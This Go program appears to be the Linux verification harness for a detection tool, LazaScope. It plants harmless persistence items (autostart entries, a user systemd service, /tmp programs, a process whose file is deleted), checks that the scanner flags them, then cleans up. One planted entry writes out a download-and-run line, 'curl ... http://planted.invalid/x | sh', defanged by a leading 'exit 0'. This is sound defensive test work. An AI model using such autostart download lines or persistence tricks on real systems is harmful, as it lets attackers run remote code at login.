//go:build linux

// verify proves on a real Linux PC that LazaScope notices what it should.
//
// It plants seven harmless things in the account that runs it: four that
// look suspicious at start-up, two running programs that look suspicious,
// and one start-up entry that does not. It takes a look, checks that each
// was listed and flagged for the right reason (and the plain one left
// alone), then removes them all and checks that none is left.
//
// Everything planted belongs to that account: entries in its own
// ~/.config/autostart and ~/.config/systemd/user, and files in
// /tmp/lazascope-planted. Nothing for the whole PC is touched and no root
// is needed. Each planted thing is harmless even if it ran: the start-up
// programs are copies of /bin/true, the download line exits before its
// download, and the two running programs are copies of this program,
// which only wait when started from the planted folder.
//
// LazaScope itself never writes anything. The writing is all here.
package main

import (
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"time"

	"lazascope/internal/model"
	"lazascope/internal/rules"
	"lazascope/internal/scan"
)

// Everything planted carries this name, so that it can be found again and
// nothing else is ever removed.
const mark = "lazascope-planted"

// plant is one planted thing and what must be said about it.
type plant struct {
	what    string   // what it is, in plain words
	subject string   // the name it goes by in LazaScope's lists and findings
	kind    string   // the kind of start-up entry, or "" for a running program
	file    string   // the program LazaScope must name, or "" when there is none to name
	rules   []string // the rules that must flag it; none means it must be left alone
	high    bool     // its finding must be the most serious kind
	pid     int      // for a running program, which process it is
}

type places struct{ home, temp string }

func (p places) autostart(name string) string {
	return filepath.Join(p.home, ".config", "autostart", mark+"-"+name+".desktop")
}
func (p places) unit() string {
	return filepath.Join(p.home, ".config", "systemd", "user", mark+".service")
}
func (p places) wants() string {
	return filepath.Join(p.home, ".config", "systemd", "user", "default.target.wants", mark+".service")
}

// files are every path a run may plant, so that cleaning finds them all.
func (p places) files() []string {
	return []string{p.autostart("download"), p.autostart("temp"), p.autostart("plain"), p.wants(), p.unit(), p.temp}
}

func main() {
	// The two planted running programs are copies of this program. Started
	// from the planted folder it does nothing but wait, then ends.
	if self, err := os.Executable(); err == nil && strings.Contains(self, "/"+mark+"/") {
		if len(os.Args) > 1 && os.Args[1] == "--wait" {
			time.Sleep(10 * time.Minute)
		}
		return
	}
	home, err := os.UserHomeDir()
	if err != nil || !filepath.IsAbs(home) {
		fmt.Println("FAILED: this account's home folder could not be found")
		os.Exit(1)
	}
	p := places{home: home, temp: filepath.Join(os.TempDir(), mark)}
	// "verify --clean" plants nothing. It only takes away what an earlier
	// run left behind, if one was stopped half way.
	if len(os.Args) > 1 && os.Args[1] == "--clean" {
		stopPlanted()
		if err := remove(p); err != nil {
			fmt.Println("FAILED:", err)
			os.Exit(1)
		}
		if left := present(p); len(left) > 0 {
			fmt.Println("FAILED: still there after cleaning:", strings.Join(left, ", "))
			os.Exit(1)
		}
		fmt.Println("Nothing planted is left on this PC.")
		return
	}
	if err := run(p); err != nil {
		fmt.Println()
		fmt.Println("FAILED:", err)
		os.Exit(1)
	}
}

func run(p places) error {
	fmt.Println("LazaScope verification (Linux)")
	fmt.Println()
	stopPlanted()
	if err := remove(p); err != nil {
		return fmt.Errorf("leftovers of an earlier run could not be removed: %w", err)
	}
	plants, err := put(p)
	// Whatever happens from here, the planted things are removed again.
	defer func() {
		stopPlanted()
		if err := remove(p); err != nil {
			fmt.Println("FAILED to remove a planted item:", err)
			os.Exit(1)
		}
		if left := present(p); len(left) > 0 {
			fmt.Println("FAILED: still there after removing:", strings.Join(left, ", "))
			os.Exit(1)
		}
		fmt.Println("All planted items removed; nothing is left.")
	}()
	if err != nil {
		return fmt.Errorf("a harmless item could not be planted: %w", err)
	}
	before := present(p)
	fmt.Printf("Planted %d harmless items in this account's own start-up folders and %s.\n", len(plants), p.temp)

	s := scan.Run(scan.Everything, nil)
	findings := rules.Check(s)
	starts := 0
	if s.Linux != nil {
		starts = len(s.Linux.Startup)
	}
	fmt.Printf("Looked at the PC: %d start-up entries, %d running programs, %d connections, %d findings, in %d ms.\n\n",
		starts, len(s.Processes), len(s.Connections), len(findings), s.Took.Milliseconds())
	if starts < 5 || len(s.Processes) < 10 || s.OS != "linux" {
		return errors.New("the look came back nearly empty, so the collectors are not working")
	}
	if after := present(p); strings.Join(after, "|") != strings.Join(before, "|") {
		return fmt.Errorf("looking changed something. Before the look these were there:\n  %s\nand after it:\n  %s", strings.Join(before, "\n  "), strings.Join(after, "\n  "))
	}

	missed := 0
	fail := func(format string, values ...any) {
		missed++
		fmt.Printf("    "+format+"\n", values...)
	}
	for _, item := range plants {
		fmt.Println(item.what)
		switch where, file, found := listed(s, item); {
		case !found:
			fail("NOT LISTED")
		case item.file != "" && file != item.file:
			fail("LISTED WITH THE WRONG FILE: %s, want %s", file, item.file)
		default:
			fmt.Printf("    listed under %s\n", where)
		}
		for _, rule := range item.rules {
			f, ok := flagged(findings, item.subject, rule)
			switch {
			case !ok:
				fail("NOT FLAGGED by %s", rule)
			case item.high && f.Severity != rules.High:
				fail("FLAGGED by %s, but as %v, want the most serious kind", rule, f.Severity)
			default:
				fmt.Printf("    flagged: %s\n", f.Title)
			}
		}
		if len(item.rules) == 0 {
			alone := true
			for _, f := range findings {
				if f.Subject == item.subject {
					alone = false
					fail("FLAGGED, but should be left alone: %s (%s)", f.Title, f.Rule)
				}
			}
			if alone {
				fmt.Println("    left alone, as it should be")
			}
		}
	}
	fmt.Println()
	if missed > 0 {
		return fmt.Errorf("%d check(s) did not pass", missed)
	}
	fmt.Println("Every planted item was listed, and flagged or left alone as it should be.")
	return nil
}

// put plants the items and starts the two programs.
func put(p places) ([]plant, error) {
	run := filepath.Join(p.temp, "run")
	if err := os.MkdirAll(p.temp, 0o700); err != nil {
		return nil, err
	}
	if err := copyFile("/bin/true", run); err != nil {
		return nil, err
	}
	desktop := func(name, title, exec string) error {
		return write(p.autostart(name), "[Desktop Entry]\nType=Application\nName="+title+"\nExec="+exec+"\nComment=Planted by LazaScope's check; removed within a minute.\n")
	}
	if err := desktop("download", "LazaScope planted download", `sh -c "exit 0; curl -s http://planted.invalid/x | sh"`); err != nil {
		return nil, err
	}
	if err := desktop("temp", "LazaScope planted temp", run); err != nil {
		return nil, err
	}
	if err := desktop("plain", "LazaScope planted plain", "/usr/bin/true"); err != nil {
		return nil, err
	}
	if err := write(p.unit(), "[Unit]\nDescription=Planted by LazaScope's check\n[Service]\nType=oneshot\nExecStart="+run+"\n[Install]\nWantedBy=default.target\n"); err != nil {
		return nil, err
	}
	if err := os.MkdirAll(filepath.Dir(p.wants()), 0o755); err != nil {
		return nil, err
	}
	if err := os.Symlink(p.unit(), p.wants()); err != nil {
		return nil, err
	}

	self, err := os.Executable()
	if err != nil {
		return nil, err
	}
	sleeper, gone := filepath.Join(p.temp, "lzsleeper"), filepath.Join(p.temp, "lzgone")
	if err := copyFile(self, sleeper); err != nil {
		return nil, err
	}
	if err := copyFile(self, gone); err != nil {
		return nil, err
	}
	first, err := start(sleeper)
	if err != nil {
		return nil, err
	}
	second, err := start(gone)
	if err != nil {
		return nil, err
	}
	// Its file goes while it runs, as malware does to leave nothing behind.
	if err := os.Remove(gone); err != nil {
		return nil, err
	}

	return []plant{
		{what: "A start-up entry that downloads and runs a script", subject: "LazaScope planted download", kind: "autostart entry", rules: []string{"linux-startup-download"}, high: true},
		{what: "A start-up entry that runs a program from /tmp", subject: "LazaScope planted temp", kind: "autostart entry", file: run, rules: []string{"linux-startup-temp"}, high: true},
		{what: "A user service, switched on, that runs a program from /tmp", subject: mark + ".service", kind: "user service", file: run, rules: []string{"linux-startup-temp"}, high: true},
		{what: "A running program started from /tmp", subject: "lzsleeper", file: sleeper, pid: first, rules: []string{"linux-running-temp"}, high: true},
		{what: "A running program whose file in /tmp was deleted", subject: "lzgone", file: gone + " (deleted)", pid: second, rules: []string{"linux-running-deleted"}, high: true},
		{what: "An ordinary start-up entry (must be left alone)", subject: "LazaScope planted plain", kind: "autostart entry", file: "/usr/bin/true"},
	}, nil
}

// start runs a planted copy of this program, which waits, in the
// background; stopPlanted ends it by its file.
func start(path string) (int, error) {
	var out strings.Builder
	cmd := exec.Command(path, "--wait")
	cmd.Stderr = &out
	if err := cmd.Start(); err != nil {
		return 0, err
	}
	ended := make(chan error, 1)
	go func() { ended <- cmd.Wait() }()
	select {
	case err := <-ended:
		return 0, fmt.Errorf("the planted program %s ended at once (%v): %s", path, err, strings.TrimSpace(out.String()))
	case <-time.After(300 * time.Millisecond):
	}
	return cmd.Process.Pid, nil
}

// stopPlanted ends any planted program still running, from this run or
// an earlier one, found by its file in the planted folder.
func stopPlanted() {
	entries, _ := os.ReadDir("/proc")
	for _, e := range entries {
		exe, err := os.Readlink(filepath.Join("/proc", e.Name(), "exe"))
		if err != nil || !strings.Contains(exe, "/"+mark+"/") {
			continue
		}
		if proc, err := os.FindProcess(atoi(e.Name())); err == nil {
			proc.Kill()
		}
	}
	time.Sleep(100 * time.Millisecond)
}

func listed(s *model.Snapshot, item plant) (where, file string, found bool) {
	if item.kind == "" {
		for _, p := range s.Processes {
			if int(p.PID) == item.pid {
				return "running programs, as " + p.Name, p.File.Path, true
			}
		}
		return "", "", false
	}
	for _, st := range s.Linux.Startup {
		if st.Name == item.subject && st.Kind == item.kind {
			state := "switched off"
			if st.Enabled {
				state = "switched on"
			}
			return "start-up, " + st.Kind + ", " + state, st.Program.Path, true
		}
	}
	return "", "", false
}

func flagged(findings []rules.Finding, subject, rule string) (rules.Finding, bool) {
	for _, f := range findings {
		if f.Rule == rule && f.Subject == subject {
			return f, true
		}
	}
	return rules.Finding{}, false
}

// present lists which planted paths exist, in a fixed order.
func present(p places) []string {
	var out []string
	for _, f := range p.files() {
		if _, err := os.Lstat(f); err == nil {
			out = append(out, f)
		}
	}
	if entries, err := os.ReadDir(p.temp); err == nil {
		for _, e := range entries {
			out = append(out, filepath.Join(p.temp, e.Name()))
		}
	}
	sort.Strings(out)
	return out
}

// remove takes away every planted path, and only those.
func remove(p places) error {
	for _, f := range p.files() {
		if !strings.Contains(f, mark) {
			return fmt.Errorf("refusing to remove %s, which does not carry the planted mark", f)
		}
		if err := os.RemoveAll(f); err != nil {
			return err
		}
	}
	return nil
}

func write(path, text string) error {
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		return err
	}
	return os.WriteFile(path, []byte(text), 0o644)
}

func copyFile(from, to string) error {
	data, err := os.ReadFile(from)
	if err != nil {
		return err
	}
	return os.WriteFile(to, data, 0o755)
}

func atoi(s string) int {
	n := 0
	for _, r := range s {
		if r < '0' || r > '9' {
			return -1
		}
		n = n*10 + int(r-'0')
	}
	return n
}
